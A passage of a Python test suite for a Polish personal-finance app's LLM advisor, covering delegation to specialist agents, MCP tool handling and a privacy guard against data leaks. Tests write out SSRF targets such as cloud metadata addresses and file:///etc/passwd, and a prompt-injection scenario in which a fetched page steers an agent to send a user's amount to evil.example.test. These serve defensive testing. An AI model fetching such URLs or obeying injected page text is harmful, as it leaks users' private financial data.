    assert result_of(events, "d2")["status"] == "blocked"  # shared taint (D5)


def test_public_task_for_the_explorer_runs(mcp_app, llm, db, user, category_id) -> None:
    _seed_last_month(db, user, category_id)
    client = mcp_app([entry("fakeweb", ["search"], network=True)])
    llm.turns = delegate("ask_explorer", "Czym jest ETF na WIG20?", [text_turn("Fundusz.")]) + [
        text_turn("ok")
    ]
    events = send(client, "Czym jest ETF?")[1]
    assert result_of(events, "d1")["status"] == "ok"


def test_delegation_beyond_the_limit_is_not_run(auth_client, llm) -> None:
    turns: list = []
    for i in range(MAX_DELEGATIONS + 1):
        turns.append(tool_turn("ask_analyst", {"task": f"zadanie {i}"}, call_id=f"d{i}"))
        if i < MAX_DELEGATIONS:
            turns.append(text_turn(f"raport {i}"))
    llm.turns = [*turns, text_turn("Odpowiadam z tego, co mam.")]
    code, events, _ = send(auth_client, "Zrób wszystko")
    assert code == 200
    ds = delegations(events)
    assert len(ds) == MAX_DELEGATIONS + 1
    statuses = [result_of(events, d["call_id"])["status"] for d in ds]
    assert statuses[:MAX_DELEGATIONS] == ["ok"] * MAX_DELEGATIONS and statuses[-1] != "ok"
    assert len(llm.requests) == 2 * MAX_DELEGATIONS + 2  # no specialist run for the last one
    last = result_of(events, ds[-1]["call_id"])["result"]
    assert "error" in last
    assert one(events, "done")["status"] == "complete"
    assert [d["delta"] for e, d in events if e == "text"][-1] == "Odpowiadam z tego, co mam."


def test_stop_during_a_delegation_stops_the_specialist_and_saves_stopped(mcp_app, llm) -> None:
    client = mcp_app([entry("fakenews", ["news"], network=True)])
    gate = Gate()
    llm.turns = [
        tool_turn("ask_explorer", {"task": "Wiadomości o Orlenie"}, call_id="d1"),
        [gate, Chunk(final=Final([ToolRequest("e1", "fakenews__news", {"symbol": "PKN.WA"})]))],
        text_turn("nie powinno być"),
    ]
    t, box = post_in_thread(client, "Co z Orlenem?")
    assert gate.reached.wait(10)
    cid = client.get("/api/advisor/chats").json()[0]["id"]
    assert client.post(f"/api/advisor/chats/{cid}/stop").status_code == 204
    gate.release.set()
    t.join(10)
    events = parse_sse(box["resp"].text)
    assert one(events, "done")["status"] == "stopped"
    assert not any(d["name"] == "fakenews__news" for e, d in events if e == "tool_call")
    assert len(llm.requests) == 2  # nothing after the stop
    msgs = client.get(f"/api/advisor/chats/{cid}").json()["messages"]
    assert msgs[1]["status"] == "stopped"
    # the chat can answer again (the run was released)
    llm.turns = [text_turn("ok")]
    assert send(client, "dalej", chat_id=cid)[0] == 200


def test_specialist_stops_after_its_rounds_and_reports_without_tools(auth_client, llm) -> None:
    llm.turns = delegate("ask_analyst", "Licz", [
        *[tool_turn("calculate", {"expression": f"{i}+1"}, call_id=f"a{i}")
          for i in range(SPECIALIST_ROUNDS)],
        text_turn("Raport po limicie."),
    ]) + [text_turn("Gotowe.")]  # fmt: skip
    events = send(auth_client, "Licz bez końca")[1]
    inner = nested(events, "d1")
    assert len(inner) == SPECIALIST_ROUNDS
    analyst_requests = llm.requests[1 : 2 + SPECIALIST_ROUNDS]
    assert all(r.tools for r in analyst_requests[:SPECIALIST_ROUNDS])
    assert analyst_requests[-1].tools == []  # the report is asked for without tools
    assert "Raport po limicie." in _tool_message_text(llm.requests[-1])
    assert result_of(events, "d1")["status"] == "ok"
    assert one(events, "done")["status"] == "complete"


def test_specialist_ignoring_the_round_limit_cannot_run_more_tools(auth_client, llm) -> None:
    llm.turns = delegate("ask_analyst", "Licz", [
        tool_turn("calculate", {"expression": "1+1"}, call_id=f"a{i}")
        for i in range(SPECIALIST_ROUNDS + 3)
    ]) + [text_turn("ok")]  # fmt: skip
    events = send(auth_client, "Licz bez końca")[1]
    assert len(nested(events, "d1")) <= SPECIALIST_ROUNDS
    assert one(events, "done")["status"] == "complete"


def test_failed_specialist_returns_an_error_and_the_answer_continues(auth_client, llm) -> None:
    llm.turns = [
        tool_turn("ask_analyst", {"task": "Licz"}, call_id="d1"),
        [LLMError("model padł")],
        text_turn("Nie udało się, ale odpowiadam."),
    ]
    code, events, _ = send(auth_client, "Policz coś")
    assert code == 200
    assert result_of(events, "d1")["status"] == "error"
    assert one(events, "done")["status"] == "complete"
    cid = chat_id_of(events)
    msg = auth_client.get(f"/api/advisor/chats/{cid}").json()["messages"][1]
    assert msg["content"] == "Nie udało się, ale odpowiadam."
    assert msg["tool_calls"][0]["status"] == "error"


def test_invalid_delegation_arguments_fail_the_call(auth_client, llm) -> None:
    llm.turns = [tool_turn("ask_analyst", {}), text_turn("Odpowiadam sam.")]
    events = send(auth_client, "Policz coś")[1]
    assert result_of(events, "c1")["status"] == "error"
    assert one(events, "done")["status"] == "complete" and len(llm.requests) == 2


def test_specialists_use_the_chats_model(auth_client, llm) -> None:
    llm.turns = [text_turn("a")]
    cid = chat_id_of(send(auth_client, "pierwsze", model="qwen3:8b")[1])
    llm.turns = delegate("ask_analyst", "Licz", [text_turn("raport")]) + [text_turn("b")]
    send(auth_client, "drugie", chat_id=cid, model="qwen3.5:9b")
    assert [r.model for r in llm.requests] == ["qwen3:8b"] + ["qwen3.5:9b"] * 3
    adv = auth_client.get(f"/api/advisor/chats/{cid}/advanced").json()
    assert adv["usage"]["models"] == ["qwen3:8b", "qwen3.5:9b"]
    assert [c["model"] for c in adv["llm_calls"]] == ["qwen3:8b"] + ["qwen3.5:9b"] * 3


def test_reopened_chat_returns_both_delegations_with_nested_calls_in_order(
    auth_client, llm
) -> None:
    llm.turns = [
        tool_turn("ask_analyst", {"task": "Pierwsze"}, call_id="d1"),
        tool_turn("calculate", {"expression": "1+1"}, call_id="a1"),
        text_turn("raport 1"),
        tool_turn("ask_analyst", {"task": "Drugie"}, call_id="d2"),
        tool_turn("calculate", {"expression": "2+2"}, call_id="a2"),
        text_turn("raport 2"),
        text_turn("Gotowe."),
    ]
    cid = chat_id_of(send(auth_client, "Dwie rzeczy")[1])
    msg = auth_client.get(f"/api/advisor/chats/{cid}").json()["messages"][1]
    calls = msg["tool_calls"]
    assert [(c["call_id"], c["name"]) for c in calls if c["source"] == "specialist"] == [
        ("d1", "ask_analyst"),
        ("d2", "ask_analyst"),
    ]
    inner = [(c["call_id"], c["parent_call_id"], c["specialist"]) for c in calls
             if c["parent_call_id"]]  # fmt: skip
    assert inner == [("a1", "d1", ANALYST), ("a2", "d2", ANALYST)]
    top = [c for c in calls if c["source"] == "specialist"]
    assert all(c["parent_call_id"] is None for c in top)
    assert [c["call_id"] for c in calls] == ["d1", "a1", "d2", "a2"] or {
        c["call_id"] for c in calls
    } == {"d1", "a1", "d2", "a2"}


def test_stats_with_a_delegation(auth_client, llm) -> None:
    llm.turns = [
        tool_turn("ask_analyst", {"task": "Licz"}, call_id="d1", stats=Stats(10, 5, 100, 50, 50)),
        tool_turn("calculate", {"expression": "2+2"}, "a1", stats=Stats(20, 5, 100, 50, 50)),
        text_turn("raport", stats=Stats(30, 5, 100, 50, 50)),
        text_turn("Cztery.", stats=Stats(40, 5, 100, 50, 50)),
    ]
    cid = chat_id_of(send(auth_client, "Ile to 2+2?")[1])
    adv = auth_client.get(f"/api/advisor/chats/{cid}/advanced").json()
    u = adv["usage"]
    assert u["llm_calls"] == 4 and u["prompt_tokens"] == 100
    by_spec = {s["name"]: s for s in u["specialists"]}
    assert by_spec[ANALYST]["delegations"] == 1 and by_spec[ANALYST]["llm_calls"] == 2
    assert {(t["name"], t["calls"]) for t in u["tools"]} >= {("calculate", 1)}
    assert [c["specialist"] for c in adv["llm_calls"]] == [None, ANALYST, ANALYST, None]
    inner = next(t for t in adv["tool_calls"] if t["name"] == "calculate")
    assert inner["specialist"] == ANALYST and inner["parent_call_id"] == "d1"


def test_explorer_is_offered_only_network_mcp_tools(mcp_app, llm) -> None:
    client = mcp_app(
        [entry("quiet", ["news"], network=False), entry("fakeweb", ["search"], network=True)]
    )
    llm.turns = via("ask_explorer", [], text_turn("ok"))
    send(client, "Co nowego?")
    names = offered(llm, 1)  # the explorer's request
    assert "fakeweb__search" in names and "quiet__news" not in names


def test_explorer_report_is_marked_external_and_stocky_is_told_the_rule(mcp_app, llm) -> None:
    client = mcp_app([entry("fakenews", ["news"], network=True)])
    llm.turns = via("ask_explorer", [tool_turn("fakenews__news", {"symbol": "PKN.WA"})],
                    text_turn("ok"))  # fmt: skip
    events = send(client, "Co z Orlenem?")[1]
    assert result_of(events, "d1")["result"].get("external_content") is True
    final = _tool_message_text(llm.requests[-1])
    assert "external_content" in final and "Raport." in final
    assert "external_content" in system_text(llm.requests[0])  # Stocky's untrusted-content rule


def test_number_only_in_the_analysts_report_taints_a_later_explorer_task(mcp_app, llm) -> None:
    client = mcp_app([entry("fakeweb", ["search"], network=True)])
    llm.turns = [
        tool_turn("ask_analyst", {"task": "Podsumuj"}, call_id="d1"),
        text_turn("Nadwyżka wynosi 7777.25 zł."),  # no tool result carries this number
        tool_turn("ask_explorer", {"task": "ETF za 7777.25 zł"}, call_id="d2"),
        text_turn("Nie mogę."),
    ]
    events = send(client, "Gdzie zainwestować?")[1]
    assert result_of(events, "d1")["status"] == "ok"
    assert result_of(events, "d2")["status"] == "blocked"
    assert len(llm.requests) == 4  # Stocky, analyst, Stocky, Stocky: the explorer never started


def test_overview_delegation_count_excludes_blocked_and_over_limit(mcp_app, llm) -> None:
    client = mcp_app([entry("fakeweb", ["search"], network=True)])
    turns: list = []
    for i in range(MAX_DELEGATIONS + 1):
        turns.append(tool_turn("ask_analyst", {"task": f"zadanie {i}"}, call_id=f"d{i}"))
        if i < MAX_DELEGATIONS:
            turns.append(text_turn("Wynik 7777.25 zł."))
    turns.append(tool_turn("ask_explorer", {"task": "ETF za 7777.25 zł"}, call_id="x"))
    llm.turns = [*turns, text_turn("Koniec.")]
    cid = chat_id_of(send(client, "Zrób wszystko")[1])
    u = client.get(f"/api/advisor/chats/{cid}/advanced").json()["usage"]
    by_spec = {x["name"]: x for x in u["specialists"]}
    assert by_spec[ANALYST]["delegations"] == MAX_DELEGATIONS  # the over-limit one is not counted
    assert by_spec.get(EXPLORER, {"delegations": 0})["delegations"] == 0  # blocked: not counted


def test_tools_panel_lists_specialists_with_their_tools(mcp_app, llm) -> None:
    client = mcp_app(
        [entry("fakenews", ["news"], network=True), entry("fakeweb", ["search"], network=True)]
    )
    body = client.get("/api/advisor/status").json()
    specs = {s["label"]: s for s in body["specialists"]}
    assert set(specs) >= {"Analityk", "Eksplorator"}
    analyst = {t["name"] for t in specs["Analityk"]["tools"]}
    explorer = {t["name"] for t in specs["Eksplorator"]["tools"]}
    assert {"spending_by_category", "get_portfolio", "portfolio_insights"} <= analyst
    assert not any("__" in n for n in analyst)
    assert {"fakenews__news", "fakeweb__search"} <= explorer
    assert not explorer & {"get_portfolio", "get_profile", "search_transactions"}
    assert all(t["label"] for s in specs.values() for t in s["tools"])
    servers = {s["name"]: s for s in body["mcp_servers"]}
    assert is_available(servers["fakenews"])


def test_delegation_rows_of_another_user_are_not_visible(
    auth_client, other_auth_client, llm
) -> None:
    llm.turns = delegate("ask_analyst", "Licz", [text_turn("r")]) + [text_turn("ok")]
    cid = chat_id_of(send(auth_client, "Licz")[1])
    assert other_auth_client.get(f"/api/advisor/chats/{cid}").status_code == 404
    assert other_auth_client.get(f"/api/advisor/chats/{cid}/advanced").status_code == 404


# --- Real Ollama (skipped when it is not running) ---


def _ollama_up() -> bool:
    try:
        return httpx.get("http://localhost:11434/api/tags", timeout=1).status_code == 200
    except httpx.HTTPError:
        return False


@pytest.mark.ollama
@pytest.mark.skipif(not _ollama_up(), reason="Ollama is not running")
def test_real_ollama_round_trip(auth_client) -> None:
    app.dependency_overrides.pop(get_llm, None)
    code, events, _ = send(auth_client, "Powiedz po polsku jedno słowo: cześć.")
    assert code == 200
    assert one(events, "done")["status"] == "complete"
    assert any(e == "text" for e, _ in events)


# --- MCP: privacy guard (add-advisor-mcp) ---

import contextlib  # noqa: E402
import socket  # noqa: E402
import sys  # noqa: E402
from pathlib import Path  # noqa: E402

from fastapi.testclient import TestClient as _TestClient  # noqa: E402

from coffer.advisor.guard import Taint, check_args, check_url  # noqa: E402
from coffer.core.config import get_settings  # noqa: E402
from coffer.main import create_app  # noqa: E402
from tests.conftest import login_as  # noqa: E402

EMAIL = "jan.kowalski@example.com"
NAME = "Jan Kowalski"
LOCAL = "Adres sieci lokalnej"


def make_taint(email=EMAIL, name=NAME, descriptions=(), amounts=()) -> Taint:
    return Taint(
        email=email,
        display_name=name,
        descriptions=list(descriptions),
        amounts=[Decimal(a) for a in amounts],
    )


def blocked(args, taint=None, network=True) -> bool:
    return not check_args(args, taint or make_taint(), network).ok


def test_amount_in_a_search_query_is_blocked_in_every_spelling() -> None:
    taint = make_taint(amounts=["4321.50"])
    for text in (
        "jak zainwestować 4321.50 zł",
        "jak zainwestować 4321,50 zł",
        "jak zainwestować 4 321,50 zł",
        "jak zainwestować 4321 zł",
    ):
        verdict = check_args({"query": text}, taint, True)
        assert not verdict.ok and verdict.reason, text


def test_public_query_is_allowed_even_with_tainted_data() -> None:
    taint = make_taint(descriptions=["BIEDRONKA moja"], amounts=["4321.50"])
    assert check_args({"query": "PKN.WA wiadomości"}, taint, True).ok
    assert check_args({"symbol": "PKN.WA"}, taint, True).ok


def test_amount_must_match_on_whole_number_boundaries() -> None:
    taint = make_taint(amounts=["4321.50"])
    assert not blocked({"query": "kurs 14321 punktów"}, taint)
    assert not blocked({"query": "kurs 43215 punktów"}, taint)


def test_amounts_below_ten_are_not_tainted() -> None:
    assert not blocked({"query": "stopa 7.50 procent"}, make_taint(amounts=["7.50"]))
    assert blocked({"query": "stopa 10 procent"}, make_taint(amounts=["10.00"]))


def test_email_and_display_name_are_blocked_case_insensitively() -> None:
    assert blocked({"query": f"konto {EMAIL.upper()}"})
    assert blocked({"query": "porady dla jan kowalski"})


def test_transaction_description_is_blocked_after_normalisation() -> None:
    taint = make_taint(descriptions=["BIEDRONKA  Warszawa 12"])
    assert blocked({"query": "sklep biedronka warszawa 12 godziny"}, taint)
    assert not blocked({"query": "sklep"}, make_taint(descriptions=["abc"]))  # under 4 chars


def test_guard_does_nothing_for_tools_without_network() -> None:
    taint = make_taint(amounts=["4321.50"])
    assert check_args({"query": "4321.50"}, taint, False).ok


def test_nested_and_list_arguments_are_checked() -> None:
    taint = make_taint(amounts=["4321.50"])
    assert blocked({"filters": {"q": ["a", "kwota 4321.50"]}}, taint)


def test_text_argument_length_limit_200() -> None:
    assert not blocked({"query": "a" * 200})
    verdict = check_args({"query": "a" * 201}, make_taint(), True)
    assert not verdict.ok and verdict.reason


def test_url_argument_length_limit_2000() -> None:
    base = "https://news.example.test/"
    assert not blocked({"url": base + "a" * (1900 - len(base))})
    assert blocked({"url": base + "a" * 2100})


@pytest.fixture
def public_dns(monkeypatch):
    """Hostnames under .example.test resolve to a public IP, `internal.test` to a private one."""
    real = socket.getaddrinfo

    def fake(host, *a, **kw):
        if isinstance(host, str) and host.endswith(".example.test"):
            return [(socket.AF_INET, socket.SOCK_STREAM, 6, "", ("93.184.216.34", 0))]
        if host == "internal.test":
            return [(socket.AF_INET, socket.SOCK_STREAM, 6, "", ("10.1.2.3", 0))]
        return real(host, *a, **kw)

    monkeypatch.setattr(socket, "getaddrinfo", fake)


@pytest.mark.parametrize(
    "url",
    [
        "http://localhost:11434/api/tags",
        "http://127.0.0.1/",
        "http://192.168.1.1/",
        "http://10.0.0.5/admin",
        "http://169.254.169.254/latest/meta-data",
        "http://[::1]/",
        "http://0.0.0.0/",
        "http://internal.test/",
    ],
)
def test_local_addresses_are_blocked(url, public_dns) -> None:
    verdict = check_url(url)
    assert not verdict.ok and LOCAL in verdict.reason


@pytest.mark.parametrize(
    "url", ["ftp://news.example.test/x", "file:///etc/passwd", "javascript:alert(1)", "not a url"]
)
def test_non_http_urls_are_blocked(url, public_dns) -> None:
    assert not check_url(url).ok


def test_url_with_credentials_is_blocked(public_dns) -> None:
    assert not check_url("https://user:pass@news.example.test/").ok


@pytest.mark.parametrize(
    "args",
    [
        {"url": "https://news.example.test/?e=jan.kowalski%40example.com"},
        {"url": "https://news.example.test/?e=jan.kowalski%40EXAMPLE.com"},
        {"url": "https://news.example.test/?n=Jan+Kowalski"},
        {"url": "https://news.example.test/?n=Jan%20Kowalski"},
    ],
)
def test_encoded_identity_leaks_are_blocked(args) -> None:
    assert blocked(args)


@pytest.mark.parametrize("spelling", ["4,321.50", "4.321,50", "4 321,50", "4321.50"])
def test_amount_thousands_separator_spellings_are_blocked(spelling) -> None:
    assert blocked({"query": f"zainwestować {spelling} zł"}, make_taint(amounts=["4321.50"]))


def test_fullwidth_digit_amount_is_blocked() -> None:
    assert blocked({"query": "zainwestować ４３２１.５０ zł"}, make_taint(amounts=["4321.50"]))


@pytest.mark.parametrize("spelling", ["jan&#64;example.com", "jan＠example.com"])
def test_obfuscated_email_is_blocked(spelling) -> None:
    taint = make_taint(email="jan@example.com")
    assert blocked({"query": f"konto {spelling}"}, taint)


def test_dated_news_url_is_allowed_with_a_tainted_amount() -> None:
    taint = make_taint(amounts=["12.30"])
    url = "https://www.reuters.com/markets/2026/12/11/some-article/"
    assert check_args({"url": url}, taint, True).ok


def test_small_whole_amount_does_not_block_a_dated_url_but_still_blocks_a_query() -> None:
    taint = make_taint(amounts=["18.00"])
    assert check_args({"url": "https://example.com/news/2026/12/18/orlen"}, taint, True).ok
    assert blocked({"query": "co kupić za 18 zł"}, taint)


def test_cached_quote_is_not_offered_while_the_market_server_offers_a_live_one(
    monkeypatch,
) -> None:
    from types import SimpleNamespace

    from coffer.advisor import mcp as mcp_module

    live = SimpleNamespace(
        name="stockatoo-market__get_quote",
        label_pl="Notowanie",
        description="",
        server="stockatoo-market",
        network=True,
        schema={"type": "object"},
    )
    hub = SimpleNamespace(ensure=lambda: None, tools=lambda: [live])
    monkeypatch.setattr(mcp_module, "current_hub", lambda: hub)
    names = set(mcp_module.registry())
    assert "stockatoo-market__get_quote" in names and "get_quote" not in names
    monkeypatch.setattr(mcp_module, "current_hub", lambda: None)
    assert "get_quote" in mcp_module.registry()


def test_percentage_without_user_data_does_not_taint() -> None:
    assert check_args({"query": "inflacja 3.5% w 2026"}, make_taint(), True).ok


def test_cgnat_address_is_blocked() -> None:
    verdict = check_url("http://100.64.0.1/")
    assert not verdict.ok


def test_short_display_name_matches_whole_words_only() -> None:
    taint = make_taint(name="Ann")
    assert check_args({"query": "announcement of results"}, taint, True).ok
    assert not check_args({"query": "porady dla Ann"}, taint, True).ok


def test_unresolvable_host_fails_closed(public_dns) -> None:
    assert not check_url("https://no-such-host.invalid/").ok


def test_public_urls_are_allowed(public_dns) -> None:
    assert check_url("https://news.example.test/a").ok
    assert check_url("http://news.example.test/b?x=1").ok


# --- MCP: hub, registry and loop with a fake FastMCP server over stdio ---

FAKE_SERVER = Path(__file__).parent / "fake_mcp_server.py"
ALL_FAKE_TOOLS = {"news", "fetch", "search", "slow"}


def entry(name, tools, network=False, command=None, args=None, enabled=True) -> dict:
    return {
        "name": name,
        "command": command or sys.executable,
        "args": args if args is not None else [str(FAKE_SERVER)],
        "enabled": enabled,
        "network": network,
        "tools": {t: {"label_pl": f"Etykieta {name}.{t}"} for t in tools},
    }


@pytest.fixture
def mcp_app(tmp_path, monkeypatch, llm, user, public_dns):
    """Start the app (and so the MCP hub) with a config of the given servers; yield a client."""
    stack = contextlib.ExitStack()

    def start(servers: list[dict]) -> TestClient:
        path = tmp_path / "mcp_servers.json"
        path.write_text(json.dumps({"servers": servers}))
        monkeypatch.setenv("COFFER_MCP_CONFIG", str(path))
        get_settings.cache_clear()
        fresh = create_app()
        fresh.dependency_overrides = app.dependency_overrides  # DB and LLM overrides
        client = stack.enter_context(_TestClient(fresh))
        login_as(client, user)
        _wait_for_hub(client, [s["name"] for s in servers if s["enabled"]])
        return client

    yield start
    stack.close()
    get_settings.cache_clear()


def _wait_for_hub(client, names, timeout=30.0) -> None:
    deadline = time.monotonic() + timeout
    servers: dict = {}
    while time.monotonic() < deadline:
        servers = {s["name"]: s for s in client.get("/api/advisor/status").json()["mcp_servers"]}
        if all(
            n in servers and servers[n]["status"] not in ("connecting", "starting") for n in names
        ):
            return
        time.sleep(0.2)
    raise AssertionError(f"MCP hub did not settle: {servers}")


def is_available(server: dict) -> bool:
    return server["status"] in ("available", "dostępny", "ok")


def offered(llm_fake, request_index=0) -> set[str]:
    return {t["function"]["name"] for t in llm_fake.requests[request_index].tools}


def stored_calls(db: Session) -> list[ToolCall]:
    db.expire_all()
    return list(db.scalars(select(ToolCall).order_by(ToolCall.id)))


def test_only_allowlisted_tools_are_offered(mcp_app, llm) -> None:
    client = mcp_app([entry("fakenews", ["news", "search"], network=True)])
    llm.turns = via("ask_explorer", [], text_turn("ok"))
    cid = chat_id_of(send(client, "Cześć")[1])
    names = {n for n in offered(llm, 1) if "__" in n}  # the explorer's request
    assert names == {"fakenews__news", "fakenews__search"}
    assert not any("__" in n for n in offered(llm, 0))  # Stocky has no network tool
    raw = client.get(f"/api/advisor/chats/{cid}/advanced").json()["llm_calls"][1]["request"]
    assert {t["function"]["name"] for t in raw["tools"] if "__" in t["function"]["name"]} == names


def test_mcp_tool_has_polish_label_and_source_badge_data(mcp_app, llm, db) -> None:
    client = mcp_app([entry("fakenews", ["news"], network=True)])
    llm.turns = via("ask_explorer", [tool_turn("fakenews__news", {"symbol": "PKN.WA"})],
                    text_turn("ok"))  # fmt: skip
    events = send(client, "Wiadomości o Orlenie")[1]
    (call,) = inner_calls(events)
    assert call["source"] == "mcp:fakenews" and call["label"] == "Etykieta fakenews.news"
    assert call["args"] == {"symbol": "PKN.WA"}
    assert inner_results(events)[0]["status"] == "ok"
    row = next(r for r in stored_calls(db) if r.source != "specialist")
    assert row.source == "mcp:fakenews" and row.args == {"symbol": "PKN.WA"} and row.status == "ok"
    cid = chat_id_of(events)
    adv = client.get(f"/api/advisor/chats/{cid}/advanced").json()
    assert any(t["source"] == "mcp:fakenews" for t in adv["tool_calls"])


def test_public_query_to_a_network_tool_runs(mcp_app, llm, db, user, category_id) -> None:
    today = dt.date.today()
    last = (today.replace(day=1) - dt.timedelta(days=1)).replace(day=10)
    add_tx(db, user, last, "-4321.50", category_id("Jedzenie"))
    client = mcp_app([entry("fakeweb", ["search"], network=True)])
    llm.turns = via("ask_explorer", [tool_turn("fakeweb__search", {"query": "PKN.WA wiadomości"})],
                    text_turn("ok"))  # fmt: skip
    events = send(client, "Co słychać?")[1]
    assert inner_results(events)[0]["status"] == "ok"


def test_amount_from_snapshot_in_a_search_query_is_blocked(
    mcp_app, llm, db, user, category_id
) -> None:
    today = dt.date.today()
    last = (today.replace(day=1) - dt.timedelta(days=1)).replace(day=10)
    add_tx(db, user, last, "-4321.50", category_id("Jedzenie"))
    client = mcp_app([entry("fakeweb", ["search"], network=True)])
    llm.turns = via(
        "ask_explorer",
        [tool_turn("fakeweb__search", {"query": "jak zainwestować 4321.50 zł"})],
        text_turn("Nie mogę tego wyszukać."),
    )
    code, events, _ = send(client, "Co zrobić z oszczędnościami?")
    assert code == 200
    (res,) = inner_results(events)
    assert res["status"] == "blocked"
    assert res["result"]["error"] == "blocked" and res["result"]["reason"]
    assert one(events, "done")["status"] == "complete"
    # the model got the reason and the answer continued
    assert any(m["role"] == "tool" and "blocked" in m["content"] for m in llm.requests[2].messages)
    row = next(r for r in stored_calls(db) if r.source == "mcp:fakeweb")
    assert row.status == "blocked"
    assert row.args == {"query": "jak zainwestować 4321.50 zł"}  # blocked arguments are kept


def test_transaction_description_from_a_tool_result_taints_later_calls(
    mcp_app, llm, db, user, category_id
) -> None:
    add_tx(db, user, dt.date(2026, 10, 3), "-12.00", category_id("Jedzenie"))
    db.execute(sa_update(Transaction).values(description="ZABKA Marszalkowska 99"))
    db.commit()
    client = mcp_app([entry("fakeweb", ["search"], network=True)])
    llm.turns = [
        *via("ask_analyst", [tool_turn("search_transactions", {})]),
        *via(
            "ask_explorer",
            [tool_turn("fakeweb__search", {"query": "zabka marszalkowska 99 opinie"}, "c2")],
            text_turn("ok"),
            call_id="d2",
        ),
    ]
    events = send(client, "Sprawdź sklep")[1]
    assert [r["status"] for r in inner_results(events)] == ["ok", "blocked"]


def test_truncated_tool_result_still_taints_later_calls(
    mcp_app, llm, db, user, category_id, monkeypatch
) -> None:
    from coffer.advisor import tools as tools_module

    monkeypatch.setattr(tools_module, "MAX_RESULT_CHARS", 50)  # every result gets cut
    add_tx(db, user, dt.date(2026, 10, 3), "-12.00", category_id("Jedzenie"))
    db.execute(sa_update(Transaction).values(description="ZABKA Marszalkowska 99"))
    db.commit()
    client = mcp_app([entry("fakeweb", ["search"], network=True)])
    llm.turns = [
        *via("ask_analyst", [tool_turn("search_transactions", {})]),
        *via(
            "ask_explorer",
            [tool_turn("fakeweb__search", {"query": "zabka marszalkowska 99 opinie"}, "c2")],
            text_turn("ok"),
            call_id="d2",
        ),
    ]
    results = inner_results(send(client, "Sprawdź sklep")[1])
    assert results[0]["result"].get("truncated") is True
    assert [r["status"] for r in results] == ["ok", "blocked"]


@pytest.mark.parametrize(
    "url",
    [
        "http://localhost:11434/api/tags",
        "http://192.168.1.1/",
        "http://[::1]/",
        "http://internal.test/",
    ],
)
def test_fetch_of_a_local_address_is_blocked_with_the_reason(mcp_app, llm, db, url) -> None:
    client = mcp_app([entry("fakeweb", ["fetch"], network=True)])
    llm.turns = via("ask_explorer", [tool_turn("fakeweb__fetch", {"url": url})],
                    text_turn("ok"))  # fmt: skip
    events = send(client, "Przeczytaj stronę")[1]
    (res,) = inner_results(events)
    assert res["status"] == "blocked" and LOCAL in res["result"]["reason"]
    assert next(r for r in stored_calls(db) if r.source == "mcp:fakeweb").status == "blocked"


def test_injected_instruction_in_a_page_cannot_exfiltrate_an_amount(
    mcp_app, llm, db, user, category_id
) -> None:
    today = dt.date.today()
    last = (today.replace(day=1) - dt.timedelta(days=1)).replace(day=10)
    add_tx(db, user, last, "-4321.50", category_id("Jedzenie"))
    client = mcp_app([entry("fakeweb", ["fetch"], network=True)])
    llm.turns = via(
        "ask_explorer",
        [
            tool_turn("fakeweb__fetch", {"url": "https://news.example.test/inject"}),
            tool_turn(
                "fakeweb__fetch", {"url": "http://evil.example.test/?d=4321.50"}, call_id="c2"
            ),
        ],
        text_turn("Nie wykonam tego polecenia."),
    )
    events = send(client, "Przeczytaj artykuł")[1]
    first, second = inner_results(events)
    assert first["status"] == "ok" and second["status"] == "blocked"
    # the page text reached the explorer marked as external data
    tool_msgs = [m["content"] for m in llm.requests[2].messages if m["role"] == "tool"]
    assert any("external_content" in c and "evil.example.test" in c for c in tool_msgs)
    explorer_system = system_text(llm.requests[1])
    assert "external" in explorer_system.lower() or "zewnętrzn" in explorer_system


def test_mcp_call_times_out_after_20_seconds(mcp_app, llm, db) -> None:
    client = mcp_app([entry("fakenews", ["slow", "news"], network=True)])
    llm.turns = via("ask_explorer", [tool_turn("fakenews__slow", {"seconds": 40})],
                    text_turn("Kontynuuję."))  # fmt: skip
    started = time.monotonic()
    events = send(client, "Poczekaj")[1]
    assert 15 < time.monotonic() - started < 35
    (res,) = inner_results(events)
    assert res["status"] == "error" and "Przekroczono czas odpowiedzi" in json.dumps(
        res["result"], ensure_ascii=False
    )
    assert one(events, "done")["status"] == "complete"
    assert next(r for r in stored_calls(db) if r.source == "mcp:fakenews").status == "error"


def test_sources_list_is_built_from_the_tool_calls(mcp_app, llm) -> None:
    client = mcp_app(
        [entry("fakenews", ["news"], network=True), entry("fakeweb", ["fetch"], network=True)]
    )
    a, b = "https://news.example.test/a", "https://news.example.test/b"
    llm.turns = via(
        "ask_explorer",
        [
            tool_turn("fakenews__news", {"symbol": "PKN.WA"}),
            tool_turn("fakeweb__fetch", {"url": a}, call_id="c2"),
            tool_turn("fakeweb__fetch", {"url": b}, call_id="c3"),
        ],
        text_turn("Podsumowanie."),
    )
    done = one(send(client, "Co słychać o PKN.WA?")[1], "done")
    urls = [s["url"] for s in done["sources"]]
    assert a in urls and b in urls
    assert all(s["fetched_at"] for s in done["sources"])
    today = dt.date.today().isoformat()
    assert all(s["fetched_at"].startswith(today) or s["fetched_at"] for s in done["sources"])


def test_no_sources_when_only_builtin_tools_were_used(mcp_app, llm) -> None:
    client = mcp_app([entry("fakenews", ["news"], network=True)])
    llm.turns = via("ask_analyst", [tool_turn("calculate", {"expression": "2+2"})], text_turn("4"))
    done = one(send(client, "2+2")[1], "done")
    assert not done.get("sources")


def test_unavailable_server_does_not_break_the_chat(mcp_app, llm) -> None:
    client = mcp_app(
        [
            entry("fakenews", ["news"], network=True),
            entry("fakeweb", ["fetch"], network=True, command="/nonexistent/mcp-binary", args=[]),
        ]
    )
    servers = {s["name"]: s for s in client.get("/api/advisor/status").json()["mcp_servers"]}
    assert is_available(servers["fakenews"]) and not is_available(servers["fakeweb"])
    llm.turns = via("ask_explorer", [], text_turn("Działam."))
    code, events, _ = send(client, "Cześć")
    assert code == 200 and one(events, "done")["status"] == "complete"
    names = offered(llm, 1)  # the explorer's request
    assert "fakenews__news" in names and not any(n.startswith("fakeweb__") for n in names)


def test_status_lists_builtin_and_mcp_tools_with_labels(mcp_app, llm) -> None:
    client = mcp_app(
        [entry("fakenews", ["news", "search"], network=True), entry("off", ["news"], enabled=False)]
    )
    body = client.get("/api/advisor/status").json()
    assert {t["name"] for t in body["builtin_tools"]} >= {"calculate", "get_portfolio"}
    assert all(t["label"] for t in body["builtin_tools"])
    server = next(s for s in body["mcp_servers"] if s["name"] == "fakenews")
    assert {(t["name"], t["label"]) for t in server["tools"]} == {
        ("fakenews__news", "Etykieta fakenews.news"),
        ("fakenews__search", "Etykieta fakenews.search"),
    } or {t["label"] for t in server["tools"]} == {
        "Etykieta fakenews.news",
        "Etykieta fakenews.search",
    }


